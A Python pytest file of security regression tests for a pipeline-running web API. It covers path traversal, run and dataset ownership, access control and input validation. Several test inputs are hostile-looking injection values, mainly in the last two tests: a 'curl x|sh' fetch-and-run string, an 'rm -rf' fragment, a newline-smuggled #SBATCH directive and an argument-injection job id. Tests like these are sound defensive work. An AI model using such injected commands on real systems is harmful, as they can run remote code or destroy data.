"""Security regression tests: code paths, run folders, run and dataset ownership (Dec 2026 audit)."""

import json
from pathlib import Path

from test_runs import create_client

POLLER_TOKEN = "poller-token"


def _login(client, username: str = "test-user", password: str = "test-pass") -> dict:
    client.cookies.clear()
    response = client.post("/auth/login", json={"username": username, "password": password})
    assert response.status_code == 200, response.text
    return {"X-CSRF-Token": response.json()["csrf_token"]}


def _config(tmp_path: Path, **extra) -> dict:
    return {
        "cosmx_h5ad_path": str(tmp_path / "data.h5ad"),
        "reference_h5ad_path": str(tmp_path / "ref.h5ad"),
        "cell_metadata_path": str(tmp_path / "meta.csv"),
        "n_components": 10,
        **extra,
    }


def _add_user(client, admin_headers: dict, username: str = "bob", password: str = "bobpassword") -> None:
    response = client.post(
        "/auth/users",
        json={"username": username, "password": password, "role": "user"},
        headers=admin_headers,
    )
    assert response.status_code == 200, response.text


def _write_registry(tmp_path: Path, datasets: list[dict]) -> None:
    registry = tmp_path / "registries"
    registry.mkdir(parents=True, exist_ok=True)
    (registry / "datasets.json").write_text(json.dumps({"datasets": datasets}), encoding="utf-8")


def test_template_path_outside_pipeline_assets_is_rejected(tmp_path: Path) -> None:
    secret = tmp_path.parent / f"{tmp_path.name}_secret.env"
    secret.write_text("SESSION_SECRET=super-secret-value\n", encoding="utf-8")
    client = create_client(tmp_path)
    with client:
        headers = _login(client)
        response = client.post(
            "/runs",
            json={
                "run_name": "leak",
                "submit": False,
                "queue": False,
                "config": _config(tmp_path, template_path=str(secret), stages=["cell2loc"]),
            },
            headers=headers,
        )
        assert response.status_code == 400
        assert "pipeline_assets" in response.text
        assert not list((tmp_path / "runs").rglob("*_pipeline.py"))


def test_relative_script_path_escaping_pipeline_assets_is_rejected(tmp_path: Path) -> None:
    client = create_client(tmp_path)
    with client:
        headers = _login(client)
        response = client.post(
            "/runs/dry-run",
            json={
                "run_name": "escape",
                "config": _config(tmp_path, mlp_script_path="pipeline_assets/../apps/api/app/settings.py"),
                "check_paths": False,
            },
            headers=headers,
        )
        assert response.status_code == 400
        assert "mlp_script_path" in response.text


def test_preset_script_paths_are_accepted() -> None:
    from app.runner import enforce_code_paths

    enforce_code_paths(
        {
            "template_path": "pipeline_assets/scripts/IBD_3000epochs_500samples_NMF-k4.py",
            "mlp_script_path": "pipeline_assets/IBD_MLP_LeakageSafe.py",
            "post_nmf_notebook_path": "pipeline_assets/IBD_Post_NMF_Analysis.ipynb",
        }
    )


def test_dry_run_cannot_overwrite_existing_run_config(tmp_path: Path) -> None:
    client = create_client(tmp_path)
    with client:
        headers = _login(client)
        created = client.post("/runs", json={"run_name": "victim", "queue": True, "config": _config(tmp_path)}, headers=headers)
        assert created.status_code == 200, created.text
        config_path = Path(created.json()["config_path"])

        response = client.post(
            "/runs/dry-run",
            json={"run_name": "victim", "config": _config(tmp_path, n_components=99), "check_paths": False},
            headers=headers,
        )
        assert response.status_code == 409
        assert json.loads(config_path.read_text(encoding="utf-8"))["n_components"] == 10


def test_run_dir_must_be_the_runs_own_folder(tmp_path: Path) -> None:
    client = create_client(tmp_path)
    with client:
        headers = _login(client)
        created = client.post("/runs", json={"run_name": "victim", "queue": True, "config": _config(tmp_path)}, headers=headers)
        assert created.status_code == 200, created.text
        config_path = Path(created.json()["config_path"])

        response = client.post(
            "/runs",
            json={
                "run_name": "attacker",
                "queue": True,
                "config": _config(tmp_path, n_components=77, run_dir=str(tmp_path / "runs" / "victim")),
            },
            headers=headers,
        )
        assert response.status_code == 400
        assert json.loads(config_path.read_text(encoding="utf-8"))["n_components"] == 10


def test_output_dir_cannot_expose_runs_root_uploads_or_other_runs(tmp_path: Path) -> None:
    client = create_client(tmp_path)
    with client:
        headers = _login(client)
        assert client.post("/runs", json={"run_name": "victim", "queue": True, "config": _config(tmp_path)}, headers=headers).status_code == 200
        for index, output_dir in enumerate(
            [
                tmp_path / "runs",
                tmp_path / "uploads",
                tmp_path / "uploads" / "someone" / "dataset",
                tmp_path,
            ]
        ):
            response = client.post(
                "/runs",
                json={"run_name": f"probe{index}", "queue": True, "config": _config(tmp_path, output_dir=str(output_dir))},
                headers=headers,
            )
            assert response.status_code == 400, (output_dir, response.text)

        # Shared split-workflow folders that belong to no run stay allowed.
        shared = client.post(
            "/runs",
            json={
                "run_name": "split_downstream",
                "queue": True,
                "config": _config(tmp_path, output_dir=str(tmp_path / "runs" / "preset_split" / "outputs")),
            },
            headers=headers,
        )
        assert shared.status_code == 200, shared.text

        # A downstream run may read its owner's upstream run folder, but not another user's.
        own_upstream = client.post(
            "/runs",
            json={
                "run_name": "victim_downstream",
                "queue": True,
                "config": _config(tmp_path, output_dir=str(tmp_path / "runs" / "victim" / "outputs")),
            },
            headers=headers,
        )
        assert own_upstream.status_code == 200, own_upstream.text
        _add_user(client, headers)
        bob = _login(client, "bob", "bobpassword")
        for path in ("runs/dry-run", "runs"):
            response = client.post(
                f"/{path}",
                json={
                    "run_name": "bob_peek",
                    "queue": True,
                    "check_paths": False,
                    "config": _config(tmp_path, output_dir=str(tmp_path / "runs" / "victim" / "outputs")),
                },
                headers=bob,
            )
            assert response.status_code == 400, (path, response.text)
            assert "another user" in response.text


def test_reserved_run_names_are_rejected(tmp_path: Path) -> None:
    client = create_client(
        tmp_path,
        extra_env={"DATA_UPLOADS_DIR": str(tmp_path / "runs" / "public_uploads" / "datasets")},
    )
    with client:
        headers = _login(client)
        response = client.post(
            "/runs",
            json={"run_name": "public_uploads", "queue": True, "config": _config(tmp_path)},
            headers=headers,
        )
        assert response.status_code == 400
        assert "reserved" in response.text


def test_users_only_see_and_control_their_own_runs(tmp_path: Path) -> None:
    client = create_client(tmp_path)
    with client:
        admin = _login(client)
        _add_user(client, admin)
        created = client.post("/runs", json={"run_name": "adminrun", "queue": True, "config": _config(tmp_path)}, headers=admin)
        assert created.status_code == 200, created.text
        assert created.json()["created_by"] == "test-user"
        run_id = created.json()["id"]

        bob = _login(client, "bob", "bobpassword")
        assert client.get("/runs").json() == []
        assert client.get(f"/runs/{run_id}").status_code == 404
        assert client.get(f"/runs/{run_id}/logs").status_code == 404
        assert client.get(f"/runs/{run_id}/artifacts").status_code == 404
        assert client.get(f"/runs/{run_id}/artifact", params={"path": "config.json"}).status_code == 404
        assert client.get(f"/runs/{run_id}/summary").status_code == 404
        assert client.get(f"/runs/{run_id}/share").status_code == 404
        assert client.post(f"/runs/{run_id}/share", json={}, headers=bob).status_code == 404
        assert client.delete(f"/runs/{run_id}/share", headers=bob).status_code == 404
        assert client.post(f"/runs/{run_id}/cancel", headers=bob).status_code == 404
        assert client.post(f"/runs/{run_id}/rerun", json={"run_name": "stolen"}, headers=bob).status_code == 404

        own = client.post("/runs", json={"run_name": "bobrun", "queue": True, "config": _config(tmp_path)}, headers=bob)
        assert own.status_code == 200, own.text
        assert [run["run_name"] for run in client.get("/runs").json()] == ["bobrun"]

        _login(client)
        assert {run["run_name"] for run in client.get("/runs").json()} == {"adminrun", "bobrun"}
        assert client.get(f"/runs/{run_id}").json()["status"] == "queued"


def test_users_cannot_change_other_users_datasets(tmp_path: Path) -> None:
    client = create_client(tmp_path)
    _write_registry(
        tmp_path,
        [
            {"id": "curated", "label": "Curated", "staged_path": "/x", "public": True},
            {"id": "theirs", "label": "Theirs", "staged_path": "/y", "public": True, "uploaded_by": "test-user"},
            {"id": "mine", "label": "Mine", "staged_path": "/z", "public": True, "uploaded_by": "bob"},
        ],
    )
    with client:
        admin = _login(client)
        _add_user(client, admin)
        bob = _login(client, "bob", "bobpassword")
        for dataset_id in ("curated", "theirs"):
            assert client.patch(f"/datasets/{dataset_id}", json={"label": "pwned"}, headers=bob).status_code == 403
            assert client.delete(f"/datasets/{dataset_id}", headers=bob).status_code == 403
        finalize = client.post(
            "/datasets/upload/finalize",
            json={
                "dataset_id": "curated",
                "label": "Replaced",
                "organ": "skin",
                "platform": "visium",
                "staged_upload_id": "upload-staged-0001",
                "cell_metadata_upload_id": "upload-meta-0001",
            },
            headers=bob,
        )
        assert finalize.status_code == 403
        assert client.patch("/datasets/mine", json={"label": "Renamed"}, headers=bob).status_code == 200

        admin = _login(client)
        assert client.patch("/datasets/curated", json={"label": "Curated v2"}, headers=admin).status_code == 200
        labels = {item["id"]: item["label"] for item in client.get("/datasets").json()}
        assert labels["curated"] == "Curated v2"
        assert labels["theirs"] == "Theirs"


def test_public_dataset_list_requires_sign_in(tmp_path: Path) -> None:
    client = create_client(tmp_path)
    with client:
        assert client.get("/datasets/public").status_code == 401


def test_report_submission_rejects_non_numeric_job_ids(tmp_path: Path) -> None:
    client = create_client(tmp_path, extra_env={"QUEUE_POLLER_TOKEN": POLLER_TOKEN})
    with client:
        headers = _login(client)
        created = client.post("/runs", json={"run_name": "queued", "queue": True, "config": _config(tmp_path)}, headers=headers)
        assert created.status_code == 200, created.text
        claim = client.post("/queue/claim", headers={"X-Queue-Token": POLLER_TOKEN})
        assert claim.status_code == 200, claim.text
        job = claim.json()["job"]
        response = client.post(
            "/queue/report-submission",
            data={"run_id": job["run_id"], "claim_id": job["claim_id"], "slurm_job_id": "--user=svc"},
            headers={"X-Queue-Token": POLLER_TOKEN},
        )
        assert response.status_code == 400


def test_validation_does_not_read_files_outside_artifact_roots(tmp_path: Path) -> None:
    create_client(tmp_path)
    import pytest
    from app import validation

    outside = tmp_path.parent / f"{tmp_path.name}_outside.csv"
    outside.write_text("secret_column,other\n1,2\n", encoding="utf-8")
    with pytest.raises(ValueError):
        validation._read_metadata_header(outside)


def test_preflight_fallback_rejects_unsafe_slurm_fields() -> None:
    from app.preflight_runner import _validate_preflight_slurm

    assert _validate_preflight_slurm({"conda_env": "base; curl x|sh"})
    assert _validate_preflight_slurm({"account": "lab\n#SBATCH --qos=other"})
    assert _validate_preflight_slurm({"time": "1:00; rm -rf"})
    assert not _validate_preflight_slurm({"conda_env": "/blue/lab/envs/distill", "time": "00:10:00", "mem": "8gb"})
